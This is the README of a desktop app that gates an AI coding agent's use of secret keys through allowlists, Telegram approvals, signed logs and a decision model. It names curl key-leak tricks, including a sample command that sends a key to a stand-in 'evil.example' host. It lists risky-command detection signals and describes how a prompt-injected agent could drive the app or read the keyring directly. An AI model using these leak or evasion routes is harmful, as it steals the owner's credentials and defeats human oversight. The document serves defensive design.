# Keyring

Keyring is the desktop front end (GTK4) for the local secrets vault in this repository, `claude-vault`.
You use it to add keys, decide how Claude may use them, approve or deny requests, and read the history.

**The promise:** Claude uses your keys without seeing them. Claude only knows key names. The vault injects the
value as an environment variable into a command it runs, and scrubs the output before Claude reads it.

## What it does not promise

Read this before trusting it with anything important (full version in the top-level `README.md`).

- **Network egress is not sandboxed.** For an `Allow` key, the command allowlist is the only thing limiting where
  the key can be sent.
- **An approved command that receives a key can use it.** Only approve what you would run yourself.
- **Any program running as your user can ask the keyring for a value.** That includes Claude's own Bash tool.
  Add the Claude Code deny rules from the top-level README and keep important keys on `Ask me`.
- **The output scrubber is not magic.** A command that deliberately transforms a key (reverses it, for example)
  can get past it. Such commands are flagged and sent to you.
- **The decision model learns from you.** If you approve bad requests, it learns bad habits.
- **Telegram sees approval messages:** key names and command text, never values.

## Opening Keyring

- Open the app grid and click **Keyring**, or run `keyring-app` in a terminal.
- The sidebar shows **Vault running** when the app can reach the daemon.
- If it says **Vault not running**, the daemon is down. The daemon is the systemd user service `claude-vault`:

```bash
systemctl --user status claude-vault
systemctl --user restart claude-vault
journalctl --user -u claude-vault -n 50
```

Keyring itself holds no secrets and cannot authorise anything on its own (see "Why the app can't approve on its
own"). Closing it does not stop the vault; approvals then go to Telegram only (or time out and are denied if
Telegram is not set up).

## Adding a key

Click **Add key**.

| Field | Rule |
|---|---|
| Name | `UPPER_SNAKE_CASE`: capital letters, digits, underscore; must not start with a digit; max 64 characters. This is how Claude refers to it, as `$OPENAI_API_KEY`. |
| Value | Write-only. It goes to your system keyring (GNOME Keyring). You cannot view it again afterwards, only replace it (**Replace value...**). |
| What it's for | A short description. The decision model reads it, so be specific ("Chatbot project, dev key"). |
| When Claude asks for it | Allow, Ask me or Deny (next section). |
| Command allowlist | Required for Allow; an extra restriction for Ask. |

Tip: do not paste keys into chat or a file first. Paste straight into the Value field.

Adding a key as **Ask me** or **Deny** needs nothing extra. Adding it directly as **Allow** is a loosening change
and needs a Telegram code (see "Changes that need a Telegram code").

## Policies: Allow, Ask me, Deny

These are exactly what `policy.py` implements.

**Allow** runs a command with no human involved, but only when all of these hold:

1. The command is a single simple command: no `;` `|` `&` `&&` `||`, no backticks, `$(...)`, redirects (`<` `>`),
   newlines, backslashes, `$'...'`, or `${...}` other than plain `${NAME}`.
2. Every `$VARIABLE` in it is one of the keys requested, written plainly as `$NAME`.
3. It fully matches that key's command allowlist.

An Allow key with no allowlist never auto-runs; every request goes to you. A key's allowlist is also enforced for
Ask keys: a command that does not match it is denied outright.

**Ask me** sends each use through: rules, then your remembered "always allow" choices, then the decision model,
then you.

**Deny** is final. Nothing, including the model or a remembered approval, overrides it. If a rule denies a
request (key set to Deny, command breaks the allowlist, allowlist unsafe), nobody is asked.

Risky-looking commands always go to a human, even on Allow keys with a matching allowlist. The rules flag
things like: dumping the environment, `echo`/`printf` of a key, piping through `base64`/`tr`/`sed`/`tee`,
copying a key into another variable (`x=$KEY`), putting a key in a URL or request body, `nc`/`ssh`/`scp`,
`eval`/`source`, and scripts reading the environment. For these the model cannot approve and
"Always allow" is not offered. This list is a warning signal, not the security boundary. The allowlist is.

## Writing a safe command allowlist

An allowlist is a regular expression that must match the **whole** command. The point is that the pattern must
not be able to admit an extra argument. A red-team review showed that with a loose pattern like
`curl ... https://api.example.com/v1/.*`, curl itself can leak the key: a second URL receives the same
`-H` header, `-K` loads an attacker-chosen config, `--libcurl` writes the header to disk and `--trace` prints it.

So Keyring refuses to save a pattern that contains:

| Rejected | Why |
|---|---|
| `.` (any character) or `[^...]` | Can match a space or quote, so it can smuggle in extra arguments. Write `\.` for a literal dot. |
| `\s`, `\S`, `\W`, `\D` | Can match spaces. |
| A class that includes a space or a quote | Same reason. |
| A token that can start with `-` (for example `[-a-z]+` right after a space) | Would admit options like `-K`. |
| Lookarounds, backreferences | Not supported. |
| Invalid regex | Obviously. |

Literal text, literal spaces, escaped characters, alternation, and classes like `[a-zA-Z0-9/_-]+` **inside** a
token (not at its start, no spaces) are fine. In patterns, escape the `$` of the key reference: `\$OPENAI_API_KEY`.

### Good examples

**OpenAI** (read-only API calls):

```
curl -sS -H "Authorization: Bearer \$OPENAI_API_KEY" https://api\.openai\.com/v1/[a-z0-9/_-]+
```

Matches `curl -sS -H "Authorization: Bearer $OPENAI_API_KEY" https://api.openai.com/v1/models`.
The path class cannot contain a space, quote, `?` or `-` at the start, so no second URL or option fits.

**GitHub API with curl** (pin the exact request):

```
curl -sS -H "Authorization: Bearer \$GITHUB_TOKEN" https://api\.github\.com/repos/[A-Za-z0-9_-]+/[A-Za-z0-9_-]+/pulls
```

The classes sit after a `/`, inside one token, so they cannot add options or arguments. Or with the `gh` CLI,
spell the whole command out:

```
gh pr list --state open
```

`gh` reads `GITHUB_TOKEN` from the environment, so the key is requested as `GITHUB_TOKEN` but never appears in the
command text. Only fixed words, no wildcards: the safest kind of allowlist.

**A local script with fixed arguments:**

```
\./deploy\.sh --env staging --dry-run
```

Only that exact command auto-runs. `./deploy.sh --env production` does not match and goes to you.

### Rejected examples

```
curl -sS -H "Authorization: Bearer \$OPENAI_API_KEY" https://api.openai.com/v1/.*
```

Rejected on save: `.` can match spaces, so `https://api.openai.com/v1/models https://evil.example -K x` would
satisfy it, and curl would send the key to the second URL.

```
\./deploy\.sh [a-z -]+
```

Rejected on save: the class matches a space and starts a token that can begin with `-`, so extra options and
arguments could be added to the script.

If you hit "Unsafe pattern", the app offers a suggested fix. Escape dots, spell the path out, and use only
non-space classes inside a single token.

## Approvals

When a request needs you, it appears under **Approvals** in Keyring and is also sent to Telegram at the same time.

- **Deny is instant, anywhere.** Press Deny in the app or on Telegram.
- **Approve happens on Telegram.** Tap Approve there. In the app you can approve only by typing a one-time
  6-digit code that the daemon sends to Telegram for that specific request. The code is single use, allows 3
  attempts, and expires with the request.
- **Without Telegram the app cannot approve.** Requests time out and are denied.
- **First answer wins.** The other place is closed (the Telegram message is edited to say where it was answered).
- **Countdown.** Each request shows "Auto-deny in m:ss". The default is 120 seconds. No answer means denied.
- **No approver at all** (Telegram not set up) means anything needing a human is denied.
- The screen shows the exact command, Claude's stated reason, the folder, the rule checks, and the decision
  model's opinion. Check the command, not the reason; the reason is Claude's own words.
- **Desktop notifications only open the window.** They have no approve buttons.

Buttons:

| Button | Effect |
|---|---|
| Approve once | Runs this one time (Telegram tap, or the 6-digit code in the app). |
| Always allow here | Remembers this **exact command, with these keys, in this folder**. Not a pattern, and it does not apply from another folder. Not offered for risky-looking commands, and a risky command is never auto-approved from memory. Adding it counts as a loosening change, so it needs the same Telegram confirmation. |
| Deny | Refuses. |

Remembered commands are stored in `~/.config/claude-vault/remembered.json`. A remembered approval still cannot
override a Deny rule or an allowlist mismatch. Removing one is a tightening change and needs no code.

Your approve/deny answers are used as training labels for the decision model. Automatic decisions (rules,
remembered, model) are never used as labels.

Very long commands are shown on Telegram as start and end with the total length. Check unusual ones in Keyring.

## Why the app can't approve on its own

Any process running as your user can impersonate or drive a desktop app: a fake Keyring window, `xdotool` or
AT-SPI clicking its buttons, D-Bus GActions. That includes a prompt-injected Claude. So a click in the app proves
nothing. The only thing such a process cannot do is read your Telegram chat. That is why approving, and
anything that loosens a policy, needs either a Telegram tap or a code that only arrived in Telegram. Keyring is a
convenience UI: it shows state, denies instantly, and relays codes you read from your phone.

## Changes that need a Telegram code

Loosening changes made in the app require a one-time code sent to Telegram, bound to the exact change shown
(same single use, 3 attempts, expiry rules as approvals):

- Deny to Ask or Allow; Ask to Allow
- Adding, changing or removing an allowlist on an Allow key
- Adding a key directly as Allow
- Adding a remembered approval ("Always allow here")

Tightening changes need no code: switching to Ask or Deny, deleting a key, removing a remembered approval,
rotating a value, editing a description, renaming, adding a key as Ask or Deny.

Without Telegram, do loosening changes with the `claude-vault` CLI in your own terminal (not through Claude).

## Activity

**Activity** lists every key use and every change (approved, denied, timed out, changed), who decided
(Allowlist, Rules, Decision model, You on Telegram, You in Keyring), and the command. Filter by outcome or key.
You can also mark past requests as routine or not, which teaches the decision model.

The **Log intact** badge means a verification passed (**Verify log now** re-runs it). It checks:

- Every entry is signed with an HMAC key held in your keyring, so editing the file and recomputing hashes fails.
- Entries are chained (each includes the previous hash) and numbered, so a removed or reordered entry in the
  middle fails.
- The log is compared with the latest **anchor**. The daemon sends an anchor (entry number plus hash) to Telegram
  hourly and keeps the latest locally. A log shorter than an anchor means the newest entries were deleted.
- The daemon re-checks every 10 minutes and alerts you on Telegram if it fails.

What it cannot prove:

- It does not show the commands were *safe*, only that the record is unaltered.
- Someone running as your user who can read the keyring could forge entries. Only the Telegram anchors are out
  of their reach, so keep that chat history and compare if you ever doubt the log.
- Without Telegram there are no external anchors, so deleting the newest entries is harder to detect.
- A log that is intact says nothing about activity that never went through the vault (anything reading the
  keyring directly).

## Decision model (Laya)

The model gives a second opinion on Ask requests: a probability that the use is routine, and a risk class
(routine, exfiltration, destructive, unusual).

- **Untrained: advisory only.** It can escalate or, when at least 85% sure of exfiltration/destructive intent,
  deny. It **never approves**. (Measured here: untrained, it scored an exfiltration command 0.80 "approve".)
- **Training** needs labelled decisions: your approve/deny answers and any labels you set in Activity. There is a
  minimum number of rows; training refuses if you have too few. Open **Decision model** and choose
  *Train on my decisions* (or run `claude-vault train` in your own terminal).
- **Trained**, it may auto-approve only when its own calibrated routing says "auto" for both questions and the
  risk is routine. Otherwise it still asks you. A trained model that was not calibrated well enough is not
  trusted and stays advisory.
- It never overrides a rule Deny, never approves a risky-looking command, and a model error counts as "ask a
  human".
- **Versions and rollback.** Every training run is saved as a version (`vYYYYMMDD-HHMMSS`) and activated.
  Activate an older version, or the untrained one, from the Decision model page if it starts approving things
  you would not.
- Loading takes a minute after the daemon starts; until then it is "still loading" and advisory.

## Telegram setup

Telegram gives you approvals and alerts on your phone, which matters when you work remotely.

1. In Telegram, message `@BotFather`, send `/newbot`, and copy the bot token.
2. In **your own terminal** (it needs a real terminal; the token is typed at a hidden prompt, never into Claude):

```bash
claude-vault telegram setup
```

3. Send any message (for example `/start`) to your new bot when asked, and confirm the chat with `y`.
4. Restart the daemon so it picks the bot up:

```bash
systemctl --user restart claude-vault
claude-vault telegram test      # optional: sends a test message
```

The bot talks to exactly one private chat (yours) and ignores everyone else. It uses outbound polling only, so
no inbound port is opened. Send `/status` to the bot to check that the vault is running.

## Troubleshooting

**"Vault not running."** Run `systemctl --user status claude-vault`, then `restart`, then
`journalctl --user -u claude-vault -n 50` for the error. If you removed the unit, reinstall it from
`systemd/claude-vault.service` into `~/.config/systemd/user/` and `systemctl --user enable --now claude-vault`.

**Keyring locked after a reboot.** Values and the log's HMAC key live in GNOME Keyring, which unlocks when you
log in to the desktop. If you only SSH in or the machine rebooted unattended, log in at the desktop once (for
example through Moonlight) and restart the daemon. Until then key use fails and the log cannot be verified.

**Telegram not answering.** Check `claude-vault telegram test`. Then check that the daemon was restarted after
setup, that the machine has internet access, and that you press the buttons from the same Telegram account you
confirmed during setup (others see "Not authorised"). A button on an old message says "already expired".
While Telegram is down the app can deny but cannot approve, and loosening changes need the CLI in your own terminal.

**"Unsafe pattern" when saving an allowlist.** See the table above. The usual causes are a bare `.`, `.*`, `\S+`,
a class containing a space, or `[^...]`. Escape dots, spell the path out, and keep classes inside one token.

**A command was denied even though the key is on Allow.** Open it in Activity and read the reason. Common ones:
the command is not simple (it has a pipe or `$(...)`), it does not match the allowlist, it references another
variable, or the key has no allowlist at all.

**Approvals time out while you are away.** That is by design (denied). Retry from Claude. Set up Telegram if you want to approve remotely; the app alone cannot approve.

**The app asks for a 6-digit code.** It was sent to your Telegram chat for that exact request or change. Codes are single use, allow 3 attempts and expire with the request; start again if it is used up.
